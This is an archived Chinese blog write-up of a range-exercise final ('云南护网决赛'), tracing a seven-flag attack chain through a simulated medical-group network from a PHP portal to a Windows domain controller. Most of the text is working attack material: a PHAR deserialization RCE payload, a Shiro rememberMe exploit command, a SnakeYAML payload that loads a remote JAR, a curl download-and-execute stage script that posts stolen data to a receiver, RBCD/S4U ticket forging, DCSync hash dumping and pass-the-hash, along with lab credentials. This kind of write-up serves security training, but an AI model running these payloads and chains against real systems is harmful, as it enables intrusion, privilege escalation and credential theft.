---
title: 云南护网决赛
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/12/20/yun-nan-hu-wang-jue-sai
published_at: '2026-12-20'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 云南护网决赛 模拟靶机1 随着医疗行业数字化转型的深入，大型医疗集团的供应商协作…
license: 版权归原作者所有
content_hash: sha256:a8d4cb6d4fa2684d0ecce30ab629c24f0bef98c6cae9f08c800b829db1e72abf
---

> **原文标题**：云南护网决赛
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/12/20/yun-nan-hu-wang-jue-sai>
> **发布日期**：2026-12-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年12月20日2026年12月23日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# 云南护网决赛

## 模拟靶机1

```
随着医疗行业数字化转型的深入，大型医疗集团的供应商协作平台、ERP 供应链系统和统一身份与文件归档平台，已成为支撑器械采购、院区运营和自动化发布等核心业务的关键基础设施。请逐层渗透，并取得对应的flag，flag共9个。
```

```
靶场渗透IP地址格式：162.18.x.125:8080

免杀场景IP地址格式：162.18.x.79

其中X与自己IP的第三位保持一致，如自己ip为170.16.1.10，则对应靶机地址如下：

靶场渗透IP地址格式：162.18.1.125:8080

免杀场景IP地址格式：162.18.1.79
```

170.16.35.252

162.18.35.125:8080

162.18.35.79

![image-20261219091119418](./images/02.webp)

```bash
Not shown: 995 closed tcp ports (conn-refused)
PORT     STATE SERVICE
22/tcp   open  ssh
25/tcp   open  smtp
110/tcp  open  pop3
143/tcp  open  imap
8080/tcp open  http-proxy
```

![image-20261219100359349](./images/03.webp)

![image-20261219110043721](./images/01.webp)

---

## 瀚宇星辰 WP

> 已取得 Flag：flag1–flag7。

### 信息收集

8080端口运行着Web服务，先做端口扫描：

![image-20261219105656767](./images/02.webp)

```bash
Not shown: 995 closed tcp ports (conn-refused)
PORT     STATE SERVICE
22/tcp   open  ssh
25/tcp   open  smtp
110/tcp  open  pop3
143/tcp  open  imap
8080/tcp open  http-proxy
```

详细信息扫描：

![image-20261219110509780](./images/04.webp)

大致知道，这台linux机器大致是跳板机。

目录扫描：

![image-20261219110908967](./images/05.webp)

大致有这么几个路径：`login`、`register`、`profile`、`assets`、`tickets`、`dashboard`。

主机与网络：

| 角色 | 地址 | 说明 |
| --- | --- | --- |
| Portal | `162.18.35.125:8080` / `172.28.20.10` | Nginx + PHP 8.1，FPM 池用户 `partner` |
| ERP | `172.28.20.20:8080` | Spring Boot + Apache Shiro 1.4.2，运行用户 `erp` |
| Nacos | `172.28.20.30:8848` | Nacos 2.2.3，`nacos` 管理员 |
| Release Agent | `172.28.20.30:8081` | 轮询 Nacos 策略并以用户 `relay` 解析 |
| OPS01 | `172.28.30.40:5985` / `172.28.40.40` | Windows Server 2019，域 `PIVOT`，WinRM 入口用户 `PIVOT\svc_deploy` |
| FS01 | `172.28.40.50` | 文件服务器，SMB 445、WinRM 5985，共享 `\\FS01\archive` |
| DC01 | `172.28.40.10` | PIVOT 域控制器，`\\DC01\C$\proof` |

攻击链：

```
Portal (partner)
  -> ERP (erp / root)
  -> Nacos + Release Agent (relay)
  -> OPS01 (PIVOT\svc_deploy)
  -> FS01 (RBCD + S4U, sun.lei)
  -> DC01 (DCSync, Administrator)
```

#### Flag 汇总

| Flag | 值 | 获取位置 | 所需权限 |
| --- | --- | --- | --- |
| flag1 | `flag1{3da71a08-deca-4a89-ae69-f82a50986b04}` | `/opt/partner/secure-attach/flag1.txt` | `partner` |
| flag2 | `flag2{506cc5ed-a553-47a8-bed5-d97dbc09258f}` | `/home/erp/flag2.txt` | `erp` |
| flag3 | `flag3{de3c5b5c-50e2-445c-83c0-9346a7abe8f2}` | `/root/flag3.txt` | `root` |
| flag4 | `flag4{64e7c5dc-72f0-4e6f-9823-ac7a05f27366}` | `/srv/relay/flag4.txt` | `relay` |
| flag5 | `flag5{c80f5a2d-34a4-4106-a8a8-8f925a25fdf9}` | OPS01 `C:\ops\proof\flag5.txt` | `PIVOT\svc_deploy`（WinRM） |
| flag6 | `flag6{a0724157-4c09-4ff7-b6f5-1cff9687fd5b}` | `\\FS01\archive\admin\flag6.txt` | `sun.lei`（RBCD + S4U） |
| flag7 | `flag7{b15c2b9a-a8d7-4591-b7e8-618db43c82ab}` | `\\DC01\C$\proof\flag7.txt` | `Administrator` Hash（DCSync + SMB Pass-the-Hash） |

### web渗透

#### Portal PHAR 元数据反序列化

##### 漏洞位置

Portal 的迁移诊断功能提供两个接口：

- `POST /api/migration-diagnostics/upload`
- `GET /api/migration-diagnostics/preview?archive=...`

`MigrationDiagnosticController::upload()` 将请求体 `archive` 字段做 Base64 解码，写入：

```
/opt/partner/uploads/<32位随机hex>.phar
```

`preview()` 在收到 `phar://` 前缀时执行：

```php
$name = substr($reference, 7);
$path = self::UPLOAD_ROOT . '/' . $name;
...
$archive = new \Phar($path);
$archive->getMetadata();
```

`new Phar()` 读取 PHAR 清单时会反序列化 metadata。关键类位于 `/opt/partner/app/src/Legacy/MigrationReport.php`：

```php
final class MigrationReport
{
    public string $formatter;
    public string $report;
    public bool $render;

    public function __destruct()
    {
        if ($this->render === true
            && is_string($this->formatter)
            && is_string($this->report)) {
            call_user_func($this->formatter, $this->report);
        }
    }
}
```

把 metadata 控制成 `MigrationReport` 对象，将 `render` 设为 `true`、`formatter` 设为 `system`、`report` 设为命令，请求结束时对象销毁，进入 `__destruct()`，即可执行任意命令。

##### 构造 PHAR

示例文件 `/opt/partner/app/public/migration-report-sample.jpg` 本身是一个用 JPEG stub 伪装的 PHAR。我们解析它的 PHAR 结构，替换 metadata 后重新计算 SHA-256 签名，再用 Python 生成新的 `.phar` 文件。核心 Python 逻辑如下：

```python
cmd = "cat /opt/partner/secure-attach/flag1.txt > /tmp/lcs_flag1.txt"
meta = (
    'O:29:"Portal\\Legacy\\MigrationReport":3:{'
    's:9:"formatter";s:6:"system";'
    f's:6:"report";s:{len(cmd)}:"{cmd}";'
    's:6:"render";b:1;}'
).encode()
# 使用 recon/build_phar.py 将 meta 写入 PHAR metadata 区并重算签名
```

最终 metadata 形如：

```
O:29:"Portal\Legacy\MigrationReport":3:{s:9:"formatter";s:6:"system";s:6:"report";s:<命令字节数>:"<命令>";s:6:"render";b:1;}
```

> `report` 的 `s:<len>` 必须使用命令的字节长度；`recon/build_phar.py`、`recon/rce_exec.py` 中已自动计算并完成 PHAR 重建。

##### 上传与触发

上传文件：

```http
POST /api/migration-diagnostics/upload HTTP/1.1
Host: 162.18.35.125:8080
Content-Type: application/json
Origin: http://127.0.0.1:8080

{"archive":"<payload.phar 文件的 Base64>"}
```

返回 201：

```json
{"ok":true,"archive":"5c7b483e71ca389affc47c62c8dc8bde.phar","preview":"/api/migration-diagnostics/preview?archive=5c7b483e71ca389affc47c62c8dc8bde.phar"}
```

随后触发预览：

```http
GET /api/migration-diagnostics/preview?archive=phar://5c7b483e71ca389affc47c62c8dc8bde.phar
```

响应本身仍是 JSON，但 `MigrationReport::__destruct()` 已在服务端执行 `system()`，以 PHP-FPM 池用户 `partner` 的权限运行。

验证身份：

```
uid=998(partner) gid=998(partner) groups=998(partner)
```

由于 `preview` 返回体不直接包含命令 stdout，在 Portal 上通过 RCE 启动了临时 HTTP 接收/文件服务（10010/10011），命令输出通过 `/tmp` 文件或 POST 回传。读取命令：

```bash
cat /opt/partner/secure-attach/flag1.txt > /tmp/lcs_flag1.txt
```

取回内容：

```
flag1{3da71a08-deca-4a89-ae69-f82a50986b04}
```

在 `/opt/partner/secure-attach/` 下还存在两个文件：

`migration-report-202611.txt`：

```
MedRelay migration diagnostic attachment
ERP endpoint: http://172.28.20.20:8080
ERP diagnostic token: M3@v8X5UTj
ERP diagnostic client log: erp-diagnostic-client.log
Configuration-center handover: see the ERP handover record after diagnostic export.
```

`erp-diagnostic-client.log` 展示了诊断客户端的请求方式，关键头为：

```http
X-Diag-Token: <redacted>
```

由此得到 ERP Spring Boot 的地址、诊断 token 和下一阶段入口。

#### 获取 ERP Heapdump

Portal 主机可以访问 ERP 内网地址 `172.28.20.20:8080`，因此在 Portal 上执行（或在 Portal 上建立到 ERP 的转发后访问）：

```bash
curl -sS \
  -H 'X-Diag-Token: M3@v8X5UTj' \
  http://172.28.20.20:8080/actuator/heapdump \
  -o /tmp/erp_heapdump.hprof
```

访问从 Portal 源地址 `172.28.20.10` 发出，ERP 诊断审计日志中对应 `outcome=granted`。heapdump 文件大小约 29 MB。

#### 从 Heapdump 提取 Shiro rememberMe 密钥

对 heapdump 做对象检索后，发现 `CookieRememberMeManager` 对象：

```
org.apache.shiro.web.mgt.CookieRememberMeManager
  decryptionCipherKey=bytes[16]=48e01a8ec02ddc15589271e53c8328a1
  encryptionCipherKey=bytes[16]=48e01a8ec02ddc15589271e53c8328a1
  cipherService=org.apache.shiro.crypto.AesCipherService
  serializer=org.apache.shiro.io.DefaultSerializer
```

16 字节密钥：

```
hex:    48 e0 1a 8e c0 2d dc 15 58 92 71 e5 3c 83 28 a1
base64: SOAajsAt3BVYknHlPIMooQ==
```

ERP 的 Shiro 版本为 1.4.2；目标 rememberMe 使用 AES-GCM 模式（ShiroAttack2 需加 `--gcm`），gadget 使用 `CommonsBeanutils1`，JDK 为 8。

#### Shiro rememberMe RCE

本环境通过 Portal 上的跳板端口 `162.18.35.125:10001` 访问 ERP 的 `8080`；若在 ERP 内网可达环境中，可直接把 `-u` 改为 `http://172.28.20.20:8080`。

```bash
java -cp shiro_attack-5.1.1-zulu-8-jfx.jar \
  com.summersec.attack.CLI.MainCLI exec \
  -u http://162.18.35.125:10001 \
  -K 'SOAajsAt3BVYknHlPIMooQ==' \
  -c 'id' \
  --gcm \
  -g CommonsBeanutils1 \
  --timeout 10 \
  --json
```

成功输出：

```
uid=998(erp) gid=998(erp) groups=998(erp)
```

读取 flag2：

将 `-c 'id'` 替换为读取 flag2 的命令：

```bash
-c 'cat /home/erp/flag2.txt'
```

内容：

```
flag2{506cc5ed-a553-47a8-bed5-d97dbc09258f}
```

##### 读取 Nacos 交接信息

同一 RCE 权限下继续读取 `/home/erp/config-center-handover.txt`，得到配置中心信息：

```
Configuration center: http://172.28.20.30:8848/nacos/
Username: nacos
The migration runbook lists these candidate passwords. One is current:
...
N0@1XFUYBf
...
Do not store Windows deployment credentials in this file.
```

本阶段有效的 Nacos 管理员密码为：

```
nacos / N0@1XFUYBf
```

这也为后续 `flag4` 的 Release Agent 利用提供了入口。

#### ERP 普通用户通过 med-diag 插件目录提权到 root

##### sudo 权限与插件加载逻辑

以 `erp` 身份执行 `sudo -n -l`，发现：

```
(root) NOPASSWD: /opt/medrelay/bin/med-diag
```

`/opt/medrelay/bin/med-diag` 会遍历执行插件目录：

```bash
#!/bin/bash
set -u
for p in /opt/medrelay/plugins/*.sh; do
  [ -f "$p" ] || continue
  /bin/bash "$p"
done
```

而 `/opt/medrelay/plugins` 的所有者和权限为 `root:erp`、`0770`，`erp` 用户可写。因此写入一个 `.sh` 插件，再触发 `sudo -n /opt/medrelay/bin/med-diag`，插件就会以 `root` 身份执行。

##### 写入插件并读取 root Flag

```bash
cat > /opt/medrelay/plugins/99-lcs.sh <<'EOF'
#!/bin/bash
cat /root/flag3.txt > /tmp/lcs_flag3.txt
chmod 644 /tmp/lcs_flag3.txt
EOF

sudo -n /opt/medrelay/bin/med-diag
cat /tmp/lcs_flag3.txt
```

本次也使用同类插件将 `/root` 和 `/home/erpadmin` 打包到 `/tmp/lcs_root.tgz` 取证，最终在 `/root/flag3.txt` 读取到：

```
flag3{de3c5b5c-50e2-445c-83c0-9346a7abe8f2}
```

`med-diag` 被配置为无密码 sudo，但它的插件目录对 `erp` 组可写，导致“以 root 身份执行用户可控脚本”。

#### Nacos 配置投毒 → Release Agent SnakeYAML 反序列化 RCE

##### 访问 Nacos

Portal 到 Nacos 的直接链路未开放，需要经 ERP 跳转。本次通过 Portal/ERP 的端口转发，把 Nacos 的 `172.28.20.30:8848` 映射到可访问入口 `162.18.35.125:10008`；请求通常还需要带上内网 Host 头：

```
Host: 172.28.20.30:8848
```

登录 Nacos 管理员：

```bash
curl -sS -X POST \
  'http://172.28.20.30:8848/nacos/v1/auth/login' \
  -d 'username=nacos&password=N0@1XFUYBf'
```

返回中的 `accessToken` 用于后续配置 API。枚举配置后发现，除默认配置外，关键配置为：

```
group: RELEASE
dataId: ops-release-policy.yaml
```

Release Agent 位于 `172.28.20.30:8081`，配置文件中的轮询周期为 5 秒；它解析该 YAML 配置时使用了可实例化任意 Java 类型的 SnakeYAML，因此可以通过 `!!` 类型标签触发反序列化。

##### 准备恶意 JAR 与 Stage 脚本

Release Agent 所在主机 `172.28.20.30` 可以访问 Portal 内网地址 `172.28.20.10`。在本实验中，我们把以下文件放在 Portal 的临时文件服务（10011 端口）上：

```
http://172.28.20.10:10011/lcs_evil.jar
http://172.28.20.10:10011/lcs_stage30.sh
```

恶意 JAR 的结构：

类名：`pwn.LcsExploit`

实现接口：`javax.script.ScriptEngineFactory`

服务发现文件：

```
META-INF/services/javax.script.ScriptEngineFactory
```

其内容为：

```
pwn.LcsExploit
```

`LcsExploit` 的静态初始化块执行：

```bash
/bin/bash -c "/usr/bin/curl -sS --max-time 10 --noproxy '*' \
  http://172.28.20.10:10011/lcs_stage30.sh \
  -o /tmp/lcs_stage30.sh && /bin/bash /tmp/lcs_stage30.sh"
```

Stage 脚本从 `/srv/relay/flag4.txt` 读取内容并回传到 Portal 的接收器，核心逻辑：

```bash
#!/bin/bash
OUT=/tmp/lcs_stage30_out.txt
{
  echo "===ID==="
  id
  hostname
  echo "===FLAG4==="
  cat /srv/relay/flag4.txt
} > "$OUT" 2>&1

curl --max-time 15 --noproxy '*' -sS \
  -X POST --data-binary @"$OUT" \
  http://172.28.20.10:10010/lcs_stage30_out.txt
```

实际可用的 `recon/lcs_evil.jar` 与 `recon/lcs_stage30.sh` 已保留在实验目录中。

##### 向 Nacos 发布 SnakeYAML Payload

发布以下内容到 `RELEASE/ops-release-policy.yaml`：

```yaml
# lcs<随机后缀>
!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://172.28.20.10:10011/lcs_evil.jar"]]]]
```

发布请求：

```bash
curl -sS -X POST \
  'http://172.28.20.30:8848/nacos/v1/cs/configs' \
  --data-urlencode 'dataId=ops-release-policy.yaml' \
  --data-urlencode 'group=RELEASE' \
  --data-urlencode 'type=yaml' \
  --data-urlencode 'content=# lcs<随机后缀>
!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://172.28.20.10:10011/lcs_evil.jar"]]]]' \
  --data-urlencode 'accessToken=<accessToken>'
```

触发原理：

1. Release Agent 轮询到 `RELEASE/ops-release-policy.yaml`；
2. SnakeYAML 遇到 `!!javax.script.ScriptEngineManager`，使用后面提供的 `URLClassLoader` 实例化对象；
3. `ScriptEngineManager` 构造时通过 `ServiceLoader` 加载 `META-INF/services/javax.script.ScriptEngineFactory` 中声明的实现类；
4. 加载 `pwn.LcsExploit` 并初始化类，其静态代码块下载并执行 `lcs_stage30.sh`。

##### 执行结果与下一阶段凭据

成功回传内容包含：

```
===ID===
uid=997(relay) gid=997(relay) groups=997(relay)
relay
...
===FLAG4===
flag4{64e7c5dc-72f0-4e6f-9823-ac7a05f27366}
```

Flag4 值：

```
flag4{64e7c5dc-72f0-4e6f-9823-ac7a05f27366}
```

同一 `relay` 权限下读取 `/srv/relay/private/deploy-credentials.ini`，获得 OPS01 的 WinRM 部署凭据：

```
账号：PIVOT\svc_deploy
口令：D3@M8x74T5
目标：172.28.30.40:5985
```

该凭据是后续 OPS01 的入口。

### 内网渗透

#### OPS01 WinRM 登录并读取 flag5

OPS01 是一台 Windows Server 2019，主机名 `OPS01`，域 `PIVOT`。它有两张网卡：运维网 `172.28.30.40/24` 和域内网 `172.28.40.40/24`，其中 `172.28.40.0/24` 为直连路由，因此 OPS01 可以作为进入 FS01、DC01 等域内主机的跳板。

使用 pywinrm，以 NTLM 认证并强制消息加密打开会话：

```python
from winrm.protocol import Protocol

protocol = Protocol(
    endpoint="http://172.28.30.40:5985/wsman",
    transport="ntlm",
    username="PIVOT\\svc_deploy",
    password="D3@M8x74T5",
    message_encryption="always",
)
shell = protocol.open_shell()
```

在会话中读取 `C:\ops\proof\flag5.txt`：

```cmd
type C:\ops\proof\flag5.txt
```

内容：

```
flag5{c80f5a2d-34a4-4106-a8a8-8f925a25fdf9}
```

继续读取归档连接器配置 `C:\ops\connector\config\connector.ini`：

```cmd
type C:\ops\connector\config\connector.ini
```

```ini
[archive-connector]
role = archive-front
mode = access-as-requesting-user
backend = \\FS01\archive
service-account = PIVOT\svc_front
spn = HTTP/archive-front.pivot.local
password = F0@aF3YuWE
archive-owner = PIVOT\sun.lei
delegation = resource-based
delegation-list = not-registered
note = 归档前端 (login PIVOT\svc_front) opens archive files as the requesting user. This login is not on the management-archive ACL. Cutover paused before FS01 registered this SPN.
```

AD 中对相关账户的描述进一步证实了权限关系：

| 账户 | AD 描述关键信息 |
| --- | --- |
| `PIVOT\svc_deploy` | Release 自动发布账号；仍未完成的 archive-front 切换保留了“在 FS01 资源委派 allow-list 上注册该前端”的权限；不是文件服务器管理员，也未获管理归档权限 |
| `PIVOT\svc_front` | Archive front-end；以请求用户身份打开 FS01 文件；cutover 暂停时未注册资源委派 allow-list；无管理归档权限 |
| `PIVOT\sun.lei` | Archive owner；仅对 FS01 管理归档拥有共享与 NTFS 权限；可被委派；不是域管理员，也不是 FS01 本地管理员 |
| `PIVOT\svc_dirsync` | 身份迁移遗留的目录同步账号；仅有复制扩展权限；凭据只存在于 FS01 管理归档中；不是域管理员 |

##### 访问 FS01 与 handover 文件

以当前 `svc_deploy` 会话直接访问 `\\FS01\archive` 返回 Access is denied；使用配置中的 `svc_front` 凭据（原始口令 `F0@aF3YuWE`）映射共享成功：

```cmd
net use W: \\FS01\archive /user:PIVOT\svc_front F0@aF3YuWE /persistent:no
dir /a W:\*
type W:\handover\readme.txt
```

共享根目录存在 `admin` 和 `handover`，`handover\readme.txt` 内容如下：

```
Archive handover
Share: \\FS01\archive
Archive front-end: 归档前端 (login PIVOT\svc_front)
Front-end service: HTTP/archive-front.pivot.local
Management archive owner: 孙磊（归档负责人） (login PIVOT\sun.lei)
The management directory is granted to the archive owner, not to the archive front-end.
The front-end is expected to open management files as that owner.
Resource delegation for the front-end was not registered when the migration paused.
```

`admin` 目录的 ACL 返回 Access is denied（`icacls`/`type` 同样返回 Access is denied），说明 `svc_front` 没有管理归档的直接读取权限。根据 readme 和 AD 描述，下一步是为 FS01 注册 RBCD，再让 `svc_front` 通过 S4U 模拟归档所有者 `sun.lei`。

#### FS01 RBCD + S4U 读取管理归档

##### 注册资源委派 allow-list

FS01 对象的 DN 为：

```
CN=FS01,CN=Computers,DC=pivot,DC=local
```

初始查询结果：

```
RBCD EMPTY
SPN WSMAN/FS01,WSMAN/FS01.pivot.local,RestrictedKrbHost/FS01,HOST/FS01,RestrictedKrbHost/FS01.pivot.local,HOST/FS01.pivot.local
```

`svc_front` 的 AD SID 为：

```
S-1-5-21-553662080-3248177977-46469367-1104
```

根据 AD 描述，`svc_deploy` 保留了在 FS01 资源委派 allow-list 中注册 archive-front 的权限。使用显式 `svc_deploy` 凭据连接 LDAP（WinRM 会话中的 NTLM 网络登录 token 不能直接用于二跳 LDAP 查询），将 `svc_front` 的 SID 写入 `msDS-AllowedToActOnBehalfOfOtherIdentity`：

```powershell
$sidStr = 'S-1-5-21-553662080-3248177977-46469367-1104'
$sd = New-Object System.Security.AccessControl.RawSecurityDescriptor(
  "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$sidStr)"
)
$bytes = New-Object byte[] $sd.BinaryLength
$sd.GetBinaryForm($bytes, 0)

$de = New-Object System.DirectoryServices.DirectoryEntry(
  'LDAP://CN=FS01,CN=Computers,DC=pivot,DC=local',
  'PIVOT\svc_deploy',
  'D3@M8x74T5'
)
$de.Properties['msDS-AllowedToActOnBehalfOfOtherIdentity'].Value = $bytes
$de.CommitChanges()
```

输出与回读：

```
RBCD_SET AQAEgBQAAAAAAAAAAAAAACQAAAABAgAAAAAABSAAAAAgAgAAAgAsAAEAAAAAACQA/wEPAAEFAAAAAAAFFQAAAIA2ACE5Q5vB9xDFAlAEAAA=
RBCD_NOW AQAEgBQAAAAAAAAAAAAAACQAAAABAgAAAAAABSAAAAAgAgAAAgAsAAEAAAAAACQA/wEPAAEFAAAAAAAFFQAAAIA2ACE5Q5vB9xDFAlAEAAA=
```

该 allow-list 允许 `svc_front` 作为服务对 FS01 进行资源型委派；随后由 `svc_front` 通过 S4U2Self/S4U2Proxy 获取 `sun.lei` 对 `CIFS/FS01.pivot.local` 的服务票。

##### svc_front 改密与 S4U2Self/S4U2Proxy

`svc_front` 原始口令来自 `connector.ini`：

```
F0@aF3YuWE
```

该口令可成功进行 SMB 映射；但在后续获取 TGT 时出现：

```
[2026-12-19 13:26:04] [*] Getting TGT for user
Kerberos SessionError: KDC_ERR_PREAUTH_FAILED(Pre-authentication information was invalid)
```

命令通过 PowerShell 在 `C:\Windows\Temp\lcsops` 中运行：

```powershell
Set-Location -LiteralPath 'C:\Windows\Temp\lcsops'
& '.\getST.exe' -ts -spn 'CIFS/FS01.pivot.local' -impersonate 'sun.lei' -dc-ip '172.28.40.10' 'pivot.local/svc_front:F0@aF3YuWE'
```

AD 属性查询显示这不是账号锁定，而是口令已被修改：

```
msDS-SupportedEncryptionTypes=28
userAccountControl=66048
pwdLastSet=2026-12-19T05:20:13.1352707Z
lockoutTime=
badPwdCount=0
logonCount=14
msDS-KeyVersionNumber=3
servicePrincipalName=HTTP/archive-front.pivot.local
```

`pwdLastSet` 对应 CST 13:20:13；`badPwdCount=0`，且 `msDS-KeyVersionNumber=3`，说明旧口令的 Kerberos preauth key 已失效。尝试通过 `svc_deploy` 直接设置 `svc_front` 口令失败，返回 `Access is denied (E_ACCESSDENIED)`；随后使用旧口令通过 LDAP **自服务 ChangePassword** 修改成功：

```powershell
$old = 'F0@aF3YuWE'
$new = 'N3wF0@aF3YuWE2026'
$path = 'LDAP://172.28.40.10/CN=svc_front,OU=ServiceAccounts,OU=Corp,DC=pivot,DC=local'
$de = New-Object System.DirectoryServices.DirectoryEntry(
  $path, 'PIVOT\svc_front', $old,
  [System.DirectoryServices.AuthenticationTypes]::Secure
)
$de.Invoke('ChangePassword', $old, $new)
```

输出：

```
CHPW_OK Secure
BIND_NEW_OK keyver=
```

因此，后续所有 Kerberos/S4U 操作使用改密后的：

```
PIVOT\svc_front / N3wF0@aF3YuWE2026
```

团队使用封装了 Impacket getST 的 `hn_s4u_read.exe`，核心参数为：

```
impersonate = sun.lei
spn         = cifs/FS01.pivot.local
dc_ip       = 172.28.40.10
target      = PIVOT.LOCAL / svc_front
password    = N3wF0@aF3YuWE2026
```

对应的 `getST.exe` 核心调用为：

```powershell
& '.\getST.exe' -ts -spn 'CIFS/FS01.pivot.local' -impersonate 'sun.lei' -dc-ip '172.28.40.10' 'pivot.local/svc_front:N3wF0@aF3YuWE2026'
```

实际输出与调用顺序：

```
Getting TGT for user
Impersonating sun.lei
Requesting S4U2self
Requesting S4U2Proxy
Saving ticket in sun.lei@[email protected]
CCACHE_FILES ['sun.lei@[email protected]']
KRB5CCNAME C:\Users\svc_deploy\sun.lei@[email protected]
SMB_LOGIN_OK
```

使用该 ccache 通过 Kerberos 登录 `\\FS01\archive` 后，以 `sun.lei` 身份枚举并读取管理目录：

```
LIST \admin\*
ENTRY . 0 16
ENTRY .. 0 16
ENTRY dirsync-config.ini 152 0
ENTRY flag6.txt 45 0
```

读取 `flag6.txt`：

```
flag6{a0724157-4c09-4ff7-b6f5-1cff9687fd5b}
```

读取 `dirsync-config.ini`：

```ini
[sync]
server = DC01.pivot.local
account = PIVOT\svc_dirsync
password = D1@KQ0Amjr
note = Legacy directory synchronization; fixed manual credential
```

本次未直接读取 `sun.lei` 口令；使用的身份来自 RBCD + S4U 的模拟票据，且 `sun.lei` 仅有管理归档共享/NTFS 权限。

#### DC01 DCSync 获取域管 Hash 并读取 flag7

`dirsync-config.ini` 给出 `svc_dirsync` 凭据，AD 描述明确其“仅有复制扩展权限”，但不是域管理员。因此可以使用 Impacket `secretsdump` 的 DRSUAPI 模式直接导出域凭据。

执行的命令：

```cmd
hn_secretsdump.exe -just-dc-ntlm -dc-ip 172.28.40.10 -hashes :bf810bf4de158aaf30cf24623e0c241b PIVOT/[email protected]
```

其中 `bf810bf4de158aaf30cf24623e0c241b` 为 `svc_dirsync` 的 NT Hash。输出：

```
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:3b5eb7d31e66d6ef6cd6df0a8c6c959c:::
...
[*] Cleaning up...
```

关键目标凭据：

```
Domain Administrator NT hash = 3b5eb7d31e66d6ef6cd6df0a8c6c959c
LM hash                     = aad3b435b51404eeaad3b435b51404ee
```

使用 Impacket smbclient（本地封装为 `smbclient.exe`），以管理员 Hash 通过 SMB 访问 DC01：

```cmd
smbclient.exe -hashes aad3b435b51404eeaad3b435b51404ee:3b5eb7d31e66d6ef6cd6df0a8c6c959c -target-ip 172.28.40.10 "PIVOT/[email protected]" -inputfile smb_dc_proof.txt
```

`smb_dc_proof.txt` 内容：

```
use C$
cd proof
cat flag7.txt
exit
```

输出关键部分：

```
# use C$
# cd proof
# cat flag7.txt
flag7{b15c2b9a-a8d7-4591-b7e8-618db43c82ab}
```

同时，共享列表枚举确认 DC01 存在 `ADMIN$`、`C$`、`IPC$`、`NETLOGON`、`SYSVOL`；`C$` 根目录存在 `proof` 目录。flag7 位于 DC01 的 `C:\proof\flag7.txt`，为该链路的终点证明：

```
flag7{b15c2b9a-a8d7-4591-b7e8-618db43c82ab}
```

至此，flag1–flag7 全部取得。

[云南护网决赛](https://grrchmy.cn/2026/12/20/yun-nan-hu-wang-jue-sai/)
<https://grrchmy.cn/2026/12/20/yun-nan-hu-wang-jue-sai/>

作者
:   清屿

发布于
:   2026年12月20日

更新于
:   2026年12月23日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#云南护网](https://grrchmy.cn/tag/%e4%ba%91%e5%8d%97%e6%8a%a4%e7%bd%91/)
[#护网决赛](https://grrchmy.cn/tag/%e6%8a%a4%e7%bd%91%e5%86%b3%e8%b5%9b/)
[#靶场渗透](https://grrchmy.cn/tag/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)
